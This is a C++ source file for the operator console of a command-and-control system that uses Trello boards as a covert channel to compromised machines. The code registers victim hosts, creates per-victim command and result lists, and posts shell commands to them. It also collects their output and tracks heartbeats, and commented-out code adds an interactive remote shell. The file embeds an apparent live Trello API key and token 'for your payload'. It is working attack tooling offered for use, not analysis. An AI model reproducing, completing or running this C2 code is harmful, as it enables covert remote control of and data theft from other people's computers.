// attacker.cpp (interactive version)
// Compile: cl /EHsc attacker.cpp /link winhttp.lib

#include "http_utils.h"
#include <iostream>
#include <thread>
#include <chrono>
#include <algorithm>
#include <cctype>
#include <map>
#include <ctime>      // for time_t, time(), tm, gmtime, etc.
#include <sstream>    // for std::istringstream
#include <iomanip>    // for std::get_time

// --- Configuration (embed these in your payload) ---

// API_KEY: this identifies your Trello application
const std::string API_KEY  = "a2375382ce03d69998c5f008cea2d7fa";
// TOKEN: this is your Trello user token, which allows access to your boards and lists
const std::string TOKEN    = "ATTA2fca34e54d2c1c8c415d35b806fd182c0ac1f2b5f92e555c4f0c53b3df5c75e4B1BBAEDA";
// BOARD_ID: this is the ID of the board where you want to manage cards
const std::string BOARD_ID = "6a6ca45a299da9a935611c82";
// STATUS_LIST_ID: this is the ID of the list where you will post commands
const std::string STATUS_LIST_ID = "6a6ca4a36f0fdda9c3e26595";
// RESULTS_LIST_ID: this is the ID of the list where you will fetch results
const std::string RESULTS_LIST_ID  = "6a7590bd3bc472c4c06ab974";
// HEARTBEAT_TIMEOUT: this is the time in seconds after which a target is considered offline
const int HEARTBEAT_TIMEOUT = 60;

// ------------------------------------------------------------
// 1. Target structure and global map
// ------------------------------------------------------------
struct Target {
    std::string systemName;
    std::string userName;
    std::string pid;
    std::string cmdListId;
    std::string resListId;
    std::string activeStatus;
    std::string lastHeartbeat;
};

// Target map: key = "SystemName|UserName|PID", value = Target struct
std::map<std::string, Target> targets;  
Target* currentTarget = nullptr;


// Simple URL encoding for special characters
std::string url_encode(const std::string& value) {
    std::ostringstream escaped;
    escaped.fill('0');
    escaped << std::hex;
    for (char c : value) {
        if (isalnum((unsigned char)c) || c == '-' || c == '_' || c == '.' || c == '~') {
            escaped << c;
        } else if (c == ' ') {
            escaped << '+';
        } else {
            escaped << '%' << std::uppercase << std::setw(2) << int((unsigned char)c);
        }
    }
    return escaped.str();
}

std::wstring BuildPath(const std::string& endpoint) {
    std::string full = endpoint;
    if (full.find('?') != std::string::npos)
        full += "&key=" + API_KEY + "&token=" + TOKEN;
    else
        full += "?key=" + API_KEY + "&token=" + TOKEN;
    return std::wstring(full.begin(), full.end());
}

// Post a command to a specific target's command list
void PostCommandToTarget(const std::string& cmdListId, const std::string& command) {
    std::string fullQuery = "?key=" + API_KEY + "&token=" + TOKEN +
                            "&idList=" + cmdListId +
                            "&name=" + url_encode(command);
    std::wstring wPath = std::wstring(L"/1/cards") + std::wstring(fullQuery.begin(), fullQuery.end());
    HttpPost(L"api.trello.com", wPath.c_str(), "");
    std::cout << "[+] Command posted.\n";
}

// Fetch and delete the oldest result card from a specific target's result list.
// Returns true if a card was found, and fills 'command' and 'output'.
bool FetchSingleResultForTarget(const std::string& resListId, std::string& command, std::string& output) {
    std::string listPath = "/1/lists/" + resListId + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) return false;

    std::vector<std::string> cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    std::vector<std::string> cardNames = JsonExtractArrayStrings(cardsJson, "name");
    std::vector<std::string> cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    if (cardIds.empty()) return false;

    command = UnescapeJson(cardNames[0]);
    output  = UnescapeJson(cardDescs[0]);

    // Delete it
    std::string deletePath = "/1/cards/" + cardIds[0];
    std::wstring wDeletePath = BuildPath(deletePath);
    HttpDelete(L"api.trello.com", wDeletePath.c_str());
    return true;
}

// Fetch all results from a target and print them
void FetchAllResultsForTarget(const std::string& resListId) {
    std::string cmd, out;
    while (FetchSingleResultForTarget(resListId, cmd, out)) {
        std::cout << out;
        if (!out.empty() && out.back() != '\n')
            std::cout << std::endl;
    }
}

// ------------------------------------------------------------
// 3. Helper: Create a Trello list and return its ID
// ------------------------------------------------------------
std::string CreateTrelloList(const std::string& boardId, const std::string& listName) {
    // Escape the name for JSON
    std::string escapedName = JsonEscape(listName);  // uses existing JsonEscape in your code
    std::cout << "[*] Creating Trello list: " << escapedName << std::endl;
    std::string jsonBody = "{\"name\":\"" + escapedName + "\",\"idBoard\":\"" + boardId + "\"}";
    std::string urlPath = "/1/lists?key=" + API_KEY + "&token=" + TOKEN;
    std::cout<< "[*] POSTing to: " << urlPath << std::endl;
    std::wstring wUrlPath(urlPath.begin(), urlPath.end());
    std::string resp = HttpPost(L"api.trello.com", wUrlPath.c_str(), jsonBody);
    std::cout << "[*] Response: " << resp << std::endl;
    return JsonExtractString(resp, "id");
}

// ------------------------------------------------------------
// 4. Main provisioning function – process the registration inbox
// ------------------------------------------------------------
void CheckForNewRegistrations() {
    // Fetch all open cards from the global RESULTS_LIST_ID (registration inbox)
    std::string listPath = "/1/lists/" + RESULTS_LIST_ID + "/cards?filter=open";
    std::wstring wListPath = BuildPath(listPath);
    std::string cardsJson = HttpGet(L"api.trello.com", wListPath.c_str());
    if (cardsJson.empty()) {
        std::cout << "[-] Failed to fetch registration cards or list empty.\n";
        return;
    }

    auto cardIds   = JsonExtractArrayStrings(cardsJson, "id");
    auto cardNames = JsonExtractArrayStrings(cardsJson, "name");
    auto cardDescs = JsonExtractArrayStrings(cardsJson, "desc");

    for (size_t i = 0; i < cardIds.size(); ++i) {
        // Expected format: SystemName|UserName|PID
        std::string combined = cardNames[i];
        size_t first  = combined.find('|');
        size_t second = combined.find('|', first + 1);
        if (first == std::string::npos || second == std::string::npos) {
            std::cout << "[-] Skipping card with invalid name format: " << combined << std::endl;
            continue;
        }

        std::string sysName  = combined.substr(0, first);
        std::string userName = combined.substr(first + 1, second - first - 1);
        std::string pid      = combined.substr(second + 1);
        std::string targetKey = combined;   // "sys|user|pid"

        // Skip if already provisioned
        if (targets.find(targetKey) != targets.end()) {
            // Optionally clean up stale registration cards here
            continue;
        }

        std::cout << "[*] New registration from: " << targetKey << std::endl;

        // Create dedicated lists
        std::string cmdListName = sysName + ":" + userName + ":" + pid + ":Commands";
        std::cout << "[*] Creating command list: " << cmdListName << std::endl;
        std::string resListName = sysName + ":" + userName + ":" + pid + ":Results";
        std::cout << "[*] Creating results list: " << resListName << std::endl;
        std::string cmdListId = CreateTrelloList(BOARD_ID, cmdListName);
        std::cout << "cmdListId: " << cmdListId << std::endl;
        std::string resListId = CreateTrelloList(BOARD_ID, resListName);
        std::cout << "resListId: " << resListId << std::endl;

        if (cmdListId.empty() || resListId.empty()) {
            std::cerr << "[-] Failed to create lists for " << targetKey << ". Skipping.\n";
            continue;
        }

        // Store target in our map
        Target t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = cmdListId;
        t.resListId  = resListId;
        targets[targetKey] = t;

        // --- Update the registration card's description with the list IDs ---
        std::string newDesc = "{\"cmdListId\":\"" + cmdListId + "\",\"resListId\":\"" + resListId + "\"}";

        // Build PUT URL
        std::string putPath = "/1/cards/" + cardIds[i] + "?key=" + API_KEY + "&token=" + TOKEN;
        std::wstring wPutPath(putPath.begin(), putPath.end());

        std::string putBody = "{\"desc\":\"" + JsonEscape(newDesc) + "\"}";
        std::string putResp = HttpPut(L"api.trello.com", wPutPath.c_str(), putBody);
        std::cout << "[+] Updated card " << cardIds[i] << " description with list IDs. Response: " << putResp << std::endl;
    }
}

void DiscoverExistingTargets() {
    std::string activeStatus;
    std::string lastHeartbeat;
    std::string boardPath = "/1/boards/" + BOARD_ID + "/lists";
    std::wstring wBoardPath = BuildPath(boardPath);
    std::string listsJson = HttpGet(L"api.trello.com", wBoardPath.c_str());
    if (listsJson.empty()) {
        std::cout << "[-] Failed to fetch board lists.\n";
        return;
    }

    auto ids   = JsonExtractArrayStrings(listsJson, "id");
    auto names = JsonExtractArrayStrings(listsJson, "name");

    // ----- Step 1: Fetch all status cards with dateLastActivity -----
    std::string statusListPath = "/1/lists/" + STATUS_LIST_ID + "/cards?filter=open&fields=name,desc,dateLastActivity";
    std::wstring wStatusListPath = BuildPath(statusListPath);
    std::string statusCardsJson = HttpGet(L"api.trello.com", wStatusListPath.c_str());

    std::vector<std::string> activeTargetKeys;
    std::vector<std::string> activeTargetDates;
    std::vector<std::string> activeTargetDescs;

    if (!statusCardsJson.empty()) {
        auto statusCardNames = JsonExtractArrayStrings(statusCardsJson, "name");
        auto statusCardDates = JsonExtractArrayStrings(statusCardsJson, "dateLastActivity");

        time_t now = time(nullptr);
        for (size_t i = 0; i < statusCardNames.size(); ++i) {
            time_t lastActivity = ParseTrelloDate(statusCardDates[i]);
            if (lastActivity == 0 || (now - lastActivity) > HEARTBEAT_TIMEOUT) {
                activeStatus = "Offline";
                lastHeartbeat = FormatUtcTime(lastActivity);
            } else {
                activeStatus = "Online";
                lastHeartbeat = FormatUtcTime(lastActivity);
            }
            activeTargetKeys.push_back(statusCardNames[i]);
            activeTargetDates.push_back(lastHeartbeat);
        }
    }

    // ----- Step 2: Scan board lists for provisioned targets, keep only those in the active list -----
    for (size_t i = 0; i < ids.size(); ++i) {
        const std::string& name = names[i];
        size_t pos = name.rfind(":Commands");
        if (pos == std::string::npos || pos == 0) continue;

        std::string baseName = name.substr(0, pos);
        // Find matching Results list
        std::string resListName = baseName + ":Results";
        std::string resListId;
        for (size_t j = 0; j < ids.size(); ++j) {
            if (names[j] == resListName) {
                resListId = ids[j];
                break;
            }
        }
        if (resListId.empty()) continue;

        // Parse baseName into systemName, userName, pid
        size_t first  = baseName.find(':');
        size_t second = baseName.find(':', first + 1);
        if (first == std::string::npos || second == std::string::npos) continue;

        std::string sysName  = baseName.substr(0, first);
        std::string userName = baseName.substr(first + 1, second - first - 1);
        std::string pid      = baseName.substr(second + 1);
        std::string targetKey = sysName + "|" + userName + "|" + pid;

        // Find this target in the active list
        auto it = std::find(activeTargetKeys.begin(), activeTargetKeys.end(), targetKey);
        if (it == activeTargetKeys.end()) continue;   // not alive

        size_t idx = std::distance(activeTargetKeys.begin(), it);
        Target t;
        t.systemName = sysName;
        t.userName   = userName;
        t.pid        = pid;
        t.cmdListId  = ids[i];
        t.resListId  = resListId;
        t.activeStatus = activeStatus;
        t.lastHeartbeat = lastHeartbeat;
        targets[targetKey] = t;

        std::cout << "[*] Active target: " << targetKey
                  << " (status: " << t.activeStatus << ")"
                  << " (last heartbeat: " << t.lastHeartbeat << ")\n";
    }

    std::cout << "[*] Total active targets: " << targets.size() << std::endl;
}

// // ------------------------------------------------------------
// // 5. Optional: Discover already provisioned targets on startup
// // ------------------------------------------------------------
// void DiscoverExistingTargets() {
//     std::string boardPath = "/1/boards/" + BOARD_ID + "/lists";
//     std::wstring wBoardPath = BuildPath(boardPath);
//     std::string listsJson = HttpGet(L"api.trello.com", wBoardPath.c_str());
//     if (listsJson.empty()) return;

//     auto ids   = JsonExtractArrayStrings(listsJson, "id");
//     auto names = JsonExtractArrayStrings(listsJson, "name");
//     for (size_t i = 0; i < ids.size(); ++i) {
//         const std::string& name = names[i];
//         size_t pos = name.find(":Commands");
//         if (pos == std::string::npos) continue;

//         // baseName = "sys:user:pid"
//         std::string baseName = name.substr(0, pos);
//         // Convert to map key (replace ':' with '|')
//         std::string key = baseName;
//         std::replace(key.begin(), key.end(), ':', '|');

//         // Find matching Results list
//         std::string resListName = baseName + ":Results";
//         std::string resListId;
//         for (size_t j = 0; j < ids.size(); ++j) {
//             if (names[j] == resListName) {
//                 resListId = ids[j];
//                 break;
//             }
//         }
//         if (resListId.empty()) continue;

//         // Parse the baseName into parts
//         size_t first  = baseName.find(':');
//         size_t second = baseName.find(':', first + 1);
//         if (first == std::string::npos || second == std::string::npos) continue;

//         Target t;
//         t.systemName = baseName.substr(0, first);
//         t.userName   = baseName.substr(first + 1, second - first - 1);
//         t.pid        = baseName.substr(second + 1);
//         t.cmdListId  = ids[i];
//         t.resListId  = resListId;
//         targets[key] = t;
//         std::cout << "[*] Loaded existing target: " << key << std::endl;
//     }
//     std::cout << "[*] Total targets discovered: " << targets.size() << std::endl;
// }


int main() {
    std::cout << "Trello C2 Attacker Console - Multi-Target\n";
    std::cout << "Discovering existing targets...\n";

    // Load previously provisioned targets
    //DiscoverExistingTargets();

    // Also check for any new registrations right now

    //CheckForNewRegistrations();
    DiscoverExistingTargets();
    return 0;
}

    // std::cout << "\nCommands:\n"
    //           << "  list               - Show all connected machines\n"
    //           << "  use <sys|user|pid> - Select a target\n"
    //           << "  send <command>     - Send command to current target\n"
    //           << "  results            - Fetch results from current target\n"
    //           << "  provision          - Manually check for new registrations\n"
    //           << "  exit               - Quit\n\n";

    // std::string userCmd;
    // while (true) {
    //     std::cout << "shell> ";
    //     std::getline(std::cin, userCmd);
    //     if (userCmd == "exit") break;

    //     if (userCmd == "list") {
    //         if (targets.empty()) {
    //             std::cout << "No targets available.\n";
    //         } else {
    //             std::cout << "Connected machines:\n";
    //             for (const auto& kv : targets) {
    //                 std::cout << "  " << kv.first;
    //                 if (currentTarget && kv.first == (currentTarget->systemName + "|" + currentTarget->userName + "|" + currentTarget->pid))
    //                     std::cout << "  <-- current";
    //                 std::cout << "\n";
    //             }
    //         }
    //     }
    //     else if (userCmd.rfind("use ", 0) == 0) {
    //         std::string key = userCmd.substr(4);
    //         auto it = targets.find(key);
    //         if (it != targets.end()) {
    //             currentTarget = &(it->second);
    //             std::cout << "[*] Switched to target: " << key << "\n";
    //         } else {
    //             std::cout << "[-] Target not found. Use 'list' to see available machines.\n";
    //         }
    //     }
    //     else if (userCmd == "provision") {
    //         CheckForNewRegistrations();
    //     }
    //     else if (userCmd.rfind("send ", 0) == 0) {
    //         if (!currentTarget) {
    //             std::cout << "[-] No target selected. Use 'use <machine>' first.\n";
    //             continue;
    //         }
    //         std::string cmd = userCmd.substr(5);
    //         PostCommandToTarget(currentTarget->cmdListId, cmd);

    //         // Wait for result (up to 30 seconds)
    //         std::string outCmd, outStr;
    //         bool gotResult = false;
    //         for (int attempt = 0; attempt < 30; ++attempt) {
    //             if (FetchSingleResultForTarget(currentTarget->resListId, outCmd, outStr)) {
    //                 std::cout << outStr;
    //                 if (!outStr.empty() && outStr.back() != '\n')
    //                     std::cout << std::endl;
    //                 gotResult = true;
    //                 break;
    //             }
    //             std::this_thread::sleep_for(std::chrono::seconds(1));
    //         }
    //         if (!gotResult)
    //             std::cout << "[!] No response within 30 seconds.\n";
    //     }
    //     else if (userCmd == "results") {
    //         if (!currentTarget) {
    //             std::cout << "[-] No target selected.\n";
    //             continue;
    //         }
    //         FetchAllResultsForTarget(currentTarget->resListId);
    //     }
    //     else {
    //         std::cout << "Unknown command. Available: list, use, send, results, provision, exit\n";
    //     }
    // }
    // return 0;



    // std::cout << "Trello C2 Attacker Console - Persistent Interactive Mode\n";
    // std::cout << "Type commands to send to the target. Type 'results' to fetch all results, or 'exit' to quit.\n";
    // std::cout << "Starting session...\n";

    // // Tell the target to open a persistent shell
    // PostCommand("!session_start");
    // std::this_thread::sleep_for(std::chrono::seconds(10));

    // std::cout << "[*] Interactive shell ready. Type 'exit' to quit.\n";
    // std::string userCmd;
    // while (true) {
    //     std::cout << "shell> ";
    //     std::getline(std::cin, userCmd);
    //     if (userCmd == "exit") break;

    //     if (userCmd == "results") {
    //         FetchAllResults();
    //         continue;
    //     }

    //     PostCommand(userCmd);

    //     // Wait for exactly one result card
    //     std::string cmd, out;
    //     bool gotResult = false;
    //     for (int attempt = 0; attempt < 30 && !gotResult; ++attempt) {
    //         if (FetchSingleResult(cmd, out)) {
    //             std::cout << out;
    //             if (!out.empty() && out.back() != '\n')
    //                 std::cout << std::endl;
    //             gotResult = true;
    //         } else {
    //             std::this_thread::sleep_for(std::chrono::seconds(1));
    //         }
    //     }
    //     if (!gotResult)
    //         std::cout << "[!] No response within 30 seconds.\n";
    // }

    // // Gracefully close the session
    // std::cout << "[*] Stopping session...\n";
    // PostCommand("!session_stop");
    // std::this_thread::sleep_for(std::chrono::seconds(3));
    // return 0;